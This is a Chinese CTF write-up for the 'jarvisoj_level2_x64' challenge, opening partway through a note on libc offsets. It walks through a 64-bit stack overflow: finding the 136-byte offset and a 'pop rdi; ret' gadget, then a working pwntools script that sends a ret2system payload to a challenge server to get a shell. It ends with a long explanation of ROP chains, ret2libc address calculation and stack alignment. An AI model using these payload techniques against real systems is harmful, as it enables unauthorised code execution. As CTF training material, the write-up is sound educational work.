虽然你只泄露了 `puts` 的真实地址，但只要你能确定当前使用的是哪一个 libc 版本，就可以知道这个 libc 里其他符号的偏移

例如某个 libc 文件内部可能是：

```
puts 偏移      = 0x0809c0
system 偏移    = 0x04f440
/bin/sh 偏移   = 0x1b3e9a
```

这些偏移在这个 libc 文件里是固定的。

所以：

```
libc.dump('puts')
```

返回的是：

```
puts 在这个 libc 里的偏移
```

```
libc.dump('system')
```

返回的是：

```
system 在这个 libc 里的偏移
```

```
libc.dump('str_bin_sh')
```

返回的是：

```
"/bin/sh" 字符串在这个 libc 里的偏移
```

# 12、jarvisoj_level2_x64（64位ROP，read栈溢出）

## 题目

![](./images/109.webp)

## 做法

开虚拟机checksec

![](./images/110.webp)

64位，没开栈保护

扔进IDA（64位），找到main，F5反编译

![](./images/111.webp)

调用了vulnerable_function函数，其他没啥，点进去看看

![](./images/112.webp)

还是没啥，点进缓冲区buf看看

完整代码如下，buf对应第9行buf

```
-0000000000000080 ; D/A/*   : change type (data/ascii/array)
-0000000000000080 ; N       : rename
-0000000000000080 ; U       : undefine
-0000000000000080 ; Use data definition commands to create local variables and function arguments.
-0000000000000080 ; Two special fields " r" and " s" represent return address and saved registers.
-0000000000000080 ; Frame size: 80; Saved regs: 8; Purge: 0
-0000000000000080 ;
-0000000000000080
-0000000000000080 buf             db ?
-000000000000007F                 db ? ; undefined
-000000000000007E                 db ? ; undefined
-000000000000007D                 db ? ; undefined
-000000000000007C                 db ? ; undefined
-000000000000007B                 db ? ; undefined
-000000000000007A                 db ? ; undefined
-0000000000000079                 db ? ; undefined
-0000000000000078                 db ? ; undefined
-0000000000000077                 db ? ; undefined
-0000000000000076                 db ? ; undefined
-0000000000000075                 db ? ; undefined
-0000000000000074                 db ? ; undefined
-0000000000000073                 db ? ; undefined
-0000000000000072                 db ? ; undefined
-0000000000000071                 db ? ; undefined
-0000000000000070                 db ? ; undefined
-000000000000006F                 db ? ; undefined
-000000000000006E                 db ? ; undefined
-000000000000006D                 db ? ; undefined
-000000000000006C                 db ? ; undefined
-000000000000006B                 db ? ; undefined
-000000000000006A                 db ? ; undefined
-0000000000000069                 db ? ; undefined
-0000000000000068                 db ? ; undefined
-0000000000000067                 db ? ; undefined
-0000000000000066                 db ? ; undefined
-0000000000000065                 db ? ; undefined
-0000000000000064                 db ? ; undefined
-0000000000000063                 db ? ; undefined
-0000000000000062                 db ? ; undefined
-0000000000000061                 db ? ; undefined
-0000000000000060                 db ? ; undefined
-000000000000005F                 db ? ; undefined
-000000000000005E                 db ? ; undefined
-000000000000005D                 db ? ; undefined
-000000000000005C                 db ? ; undefined
-000000000000005B                 db ? ; undefined
-000000000000005A                 db ? ; undefined
-0000000000000059                 db ? ; undefined
-0000000000000058                 db ? ; undefined
-0000000000000057                 db ? ; undefined
-0000000000000056                 db ? ; undefined
-0000000000000055                 db ? ; undefined
-0000000000000054                 db ? ; undefined
-0000000000000053                 db ? ; undefined
-0000000000000052                 db ? ; undefined
-0000000000000051                 db ? ; undefined
-0000000000000050                 db ? ; undefined
-000000000000004F                 db ? ; undefined
-000000000000004E                 db ? ; undefined
-000000000000004D                 db ? ; undefined
-000000000000004C                 db ? ; undefined
-000000000000004B                 db ? ; undefined
-000000000000004A                 db ? ; undefined
-0000000000000049                 db ? ; undefined
-0000000000000048                 db ? ; undefined
-0000000000000047                 db ? ; undefined
-0000000000000046                 db ? ; undefined
-0000000000000045                 db ? ; undefined
-0000000000000044                 db ? ; undefined
-0000000000000043                 db ? ; undefined
-0000000000000042                 db ? ; undefined
-0000000000000041                 db ? ; undefined
-0000000000000040                 db ? ; undefined
-000000000000003F                 db ? ; undefined
-000000000000003E                 db ? ; undefined
-000000000000003D                 db ? ; undefined
-000000000000003C                 db ? ; undefined
-000000000000003B                 db ? ; undefined
-000000000000003A                 db ? ; undefined
-0000000000000039                 db ? ; undefined
-0000000000000038                 db ? ; undefined
-0000000000000037                 db ? ; undefined
-0000000000000036                 db ? ; undefined
-0000000000000035                 db ? ; undefined
-0000000000000034                 db ? ; undefined
-0000000000000033                 db ? ; undefined
-0000000000000032                 db ? ; undefined
-0000000000000031                 db ? ; undefined
-0000000000000030                 db ? ; undefined
-000000000000002F                 db ? ; undefined
-000000000000002E                 db ? ; undefined
-000000000000002D                 db ? ; undefined
-000000000000002C                 db ? ; undefined
-000000000000002B                 db ? ; undefined
-000000000000002A                 db ? ; undefined
-0000000000000029                 db ? ; undefined
-0000000000000028                 db ? ; undefined
-0000000000000027                 db ? ; undefined
-0000000000000026                 db ? ; undefined
-0000000000000025                 db ? ; undefined
-0000000000000024                 db ? ; undefined
-0000000000000023                 db ? ; undefined
-0000000000000022                 db ? ; undefined
-0000000000000021                 db ? ; undefined
-0000000000000020                 db ? ; undefined
-000000000000001F                 db ? ; undefined
-000000000000001E                 db ? ; undefined
-000000000000001D                 db ? ; undefined
-000000000000001C                 db ? ; undefined
-000000000000001B                 db ? ; undefined
-000000000000001A                 db ? ; undefined
-0000000000000019                 db ? ; undefined
-0000000000000018                 db ? ; undefined
-0000000000000017                 db ? ; undefined
-0000000000000016                 db ? ; undefined
-0000000000000015                 db ? ; undefined
-0000000000000014                 db ? ; undefined
-0000000000000013                 db ? ; undefined
-0000000000000012                 db ? ; undefined
-0000000000000011                 db ? ; undefined
-0000000000000010                 db ? ; undefined
-000000000000000F                 db ? ; undefined
-000000000000000E                 db ? ; undefined
-000000000000000D                 db ? ; undefined
-000000000000000C                 db ? ; undefined
-000000000000000B                 db ? ; undefined
-000000000000000A                 db ? ; undefined
-0000000000000009                 db ? ; undefined
-0000000000000008                 db ? ; undefined
-0000000000000007                 db ? ; undefined
-0000000000000006                 db ? ; undefined
-0000000000000005                 db ? ; undefined
-0000000000000004                 db ? ; undefined
-0000000000000003                 db ? ; undefined
-0000000000000002                 db ? ; undefined
-0000000000000001                 db ? ; undefined
+0000000000000000  s              db 8 dup(?)
+0000000000000008  r              db 8 dup(?)
+0000000000000010
+0000000000000010 ; end of stack variables
```

栈溢出吗？先数一下吧，offset=8*16+8=136

然后按Shift+F12找后门函数

![](./images/113.webp)

找到一个system，一个/bin/sh，但是点进去没啥东西的

但是，有/bin/sh，然后我们再看到左边函数窗口有`system@plt` 的地址，我们瞬间想到可以用ROP来解这道题（不懂的看下面的《补充》）

然后因为这个文件是64位的，我们还需用ROPgadget来查询该文件的pop rdi地址

![](./images/114.webp)

```
ROPgadget --binary 文件  --only "pop|ret" | grep "rdi"（|后面的是筛选，不要|及后面的内容会弹出很多地址）
```

我们就开始编写exp

![](./images/115.webp)

代码如下

```
# 导入所需模块
from pwn import *

#与靶机连接
r = remote("node5.buuoj.cn",29666)

#构建payload
payload = b'a' * 136 + p64(0x4006b3) + p64(0x600A90) + p64(0x4004C0)

#发送payload
r.sendline(payload)

#与靶机进行交互
r.interactive()
```

常规，得出flag

![](./images/116.webp)

## 补充

为什么 64 位 ROP 里要找 `pop rdi; ret`？

因为这题是 64 位程序，而 64 位 Linux 下函数传参方式和 32 位不同

在 32 位程序里，函数参数一般放在栈上，所以构造 `system("/bin/sh")` 时

payload 可以写成：

```
payload = padding + p32(system_addr) + p32(fake_ret) + p32(binsh_addr)
```

也就是：

```
system 地址
system 返回地址
"/bin/sh" 字符串地址
```

为什么32位需要返回地址，64位程序不用？

返回地址是函数调用时为了“函数执行完后知道回到哪里继续执行”而放在栈上的；

32 位程序中，函数参数通常也放在栈上，所以 ret2system 时要在栈上伪造出 `system` 调用时需要的结构，也就是 `system 地址 + system 返回地址 + 参数地址`。其中中间的返回地址只是给 `system` 执行完后返回用的占位。

64 位程序中，第一个参数通常不是从栈上取，而是从 `rdi` 寄存器里取，所以需要先用 `pop rdi; ret` 把 `/bin/sh` 的地址放进 `rdi`，再跳到 `system` 执行。程序代码本身一般不在栈上，而是在 `.text` 段；栈上主要存放局部变量、saved rbp/ebp、返回地址以及函数调用相关的数据
但严格来说，`system` 执行完以后还是会 `ret`，它也会需要返回地址。只是 CTF 里我们拿到 shell 后，一般不关心 `system` 返回以后程序去哪了。想更稳可以在后面接一个 `exit` 地址：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
payload += p64(exit_addr)
```

好了，让我们回到64位程序ROP的payload讲解

其中第一个参数放在：

```
rdi
```

所以如果我们想执行：

```
system("/bin/sh");
```

就需要让程序满足：

```
rdi = "/bin/sh" 字符串地址
rip = system 函数地址
```

也就是说，不能像 32 位那样直接把 `/bin/sh` 地址放在 `system` 后面，因为 64 位的 `system` 不会从那里取第一个参数

我们需要先把 `/bin/sh` 的地址放进 `rdi`，然后再跳转到 `system`。

这时就要用到一个 gadget：

```
pop rdi ; ret
```

它的作用是：

```
pop rdi  → 从当前栈顶取出8字节数据，放进 `rdi` 寄存器，然后让 `rsp` 往后移动 8 字节

ret      → 从当前栈顶取出 8 字节数据，放进 `rip`，然后 CPU 跳到这个地址继续执行。
```

所以 `pop rdi; ret` 合起来是什么意思？

```
pop rdi
ret
```

合起来就是：

```
先从栈顶取 8 字节放进 rdi
再从新的栈顶取 8 字节放进 rip，让程序跳过去执行（以本题举例，跳到 `system` 以后，`system` 会按照 64 位调用约定，从 `rdi` 里取第一个参数）
```

所以 64 位 ROP 的 payload 通常是：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

执行流程可以这样理解：

```
程序返回时执行 ret
→ 跳到 pop rdi ; ret

pop rdi
→ 把栈上的 binsh_addr 弹进 rdi

ret→ 跳到 system_addr

此时：
rdi = binsh_addr
rip = system_addr
```

详细一点，就是：

函数返回时，先执行原函数的 `ret`

`ret` 会从栈顶拿 8 字节放进 `rip`，然后让程序跳过去执行

```
rip = pop_rdi_ret
rsp 往后移动 8 字节
```

于是程序跳到：

```
pop rdi
ret
```

此时栈变成：

```
rsp →  /bin/sh 字符串地址
        system@plt 地址
```

然后执行：

```
pop rdi
```

`pop rdi` 会从当前栈顶拿 8 字节，放进 `rdi`：

```
rdi = /bin/sh 字符串地址
rsp 往后移动 8 字节
```

这时候栈变成：

```
rsp →  system@plt 地址
```

接着执行 gadget 里的：

```
ret
```

这个 `ret` 又会从当前栈顶拿 8 字节放进 `rip`：

```
rip = system@plt
```

于是程序跳到 `system@plt` 执行。

此时寄存器状态正好是：

```
rdi = /bin/sh 字符串地址
rip = system@plt
```

所以效果就是：

```
system("/bin/sh");
```

---

> 为什么要用 ROPgadget？

因为我们需要在程序里找到类似这样的指令片段：

```
pop rdi ; ret
```

这个片段不一定是程序员主动写出来的，而是二进制程序中已有指令组合出来的 gadget

所以我们可以用 `ROPgadget` 来查找：

```
ROPgadget --binary 文件地址 | grep "pop rdi"
```

找到后会得到类似：

```
0x0000000000400xxx : pop rdi ; ret
```

这个地址就可以放进 payload 里。

---

> 为什么 64 位里地址要用 `p64()`？

因为 64 位程序中地址是 8 字节。
函数返回时执行 `ret`，会从栈顶取 8 字节放进 `RIP`。

所以 64 位里要用：

```
p64(addr)
```

而不是：

```
p32(addr)
```

32 位是：

```
ret 取 4 字节 → 放进 EIP
```

64 位是：

```
ret 取 8 字节 → 放进 RIP
```

---

> system 地址用哪个？

如果程序里有 `system@plt`，也可以使用 `system@plt` 的地址。

`system@plt` 可以理解成程序中调用 libc `system` 函数的跳板，它是一段可执行代码，可以作为跳转目标。

但是在很多 64 位 ret2libc 题里，程序本身不一定直接有 `system@plt`，或者我们需要先泄露 libc 地址，再计算 libc 中真正的 `system` 地址。

这时一般流程是：

```
1. 泄露某个 libc 函数地址，比如 puts
2. 根据 libc 偏移算出 libc 基地址
3. 计算 system 地址
4. 计算 "/bin/sh" 字符串地址
5. 构造第二次 ROP，执行 system("/bin/sh")
```

也就是：

```
libc_base = leaked_puts - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
```

然后 payload：

```
payload = padding
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

---

> 为什么不能用字符串里的 `"system"`？

因为字符串 `"system"` 只是普通数据，不是函数代码。

它在内存中可能只是：

```
73 79 73 74 65 6d 00s  y  s  t  e  m  \0
```

这只是字符串内容

如果把返回地址改成字符串 `"system"` 的地址，CPU 会跳到这几个字符那里，把它们当机器指令执行，大概率直接崩溃。

所以要分清：

```
system 函数地址 / system@plt 地址 → 代码地址，可以跳过去执行
"system" 字符串地址               → 数据地址，不能当函数执行
```

---

> 为什么 `/bin/sh` 字符串地址可以用？

因为 `/bin/sh` 不是拿来执行的，而是拿来当 `system` 的参数。

`system` 的函数原型可以理解成：

```
int system(const char *command);
```

它需要一个字符串地址作为参数。

所以 `/bin/sh` 的地址不是放在返回地址位置，而是要放进第一个参数寄存器 `rdi` 里。

因此 64 位 payload 里需要：

```
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

含义是：

```
pop rdi ; ret  → 把 /bin/sh 地址放进 rdi
/bin/sh 地址   → 作为 system 的第一个参数
system 地址    → 跳过去执行 system
```

---

> 为什么有时候还要加一个 ret？

64 位程序还可能遇到栈对齐问题。
有些情况下 payload 明明地址都对，但是跳到 `system` 后会崩，这时可能是栈没有按 16 字节对齐。

解决方法通常是在 `pop rdi; ret` 前面或者 `system` 前面加一个单独的 `ret` 地址：

```
payload = padding
payload += p64(ret_addr)
payload += p64(pop_rdi_ret)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

这个 `ret_addr` 的作用是让 `rsp` 多移动 8 字节，从而调整栈对齐。

---

所以ROP 可以总结成：

```
32 位：
padding + system地址 + system返回地址 + "/bin/sh"地址

64 位：
padding + pop rdi; ret + "/bin/sh"地址 + system地址
```
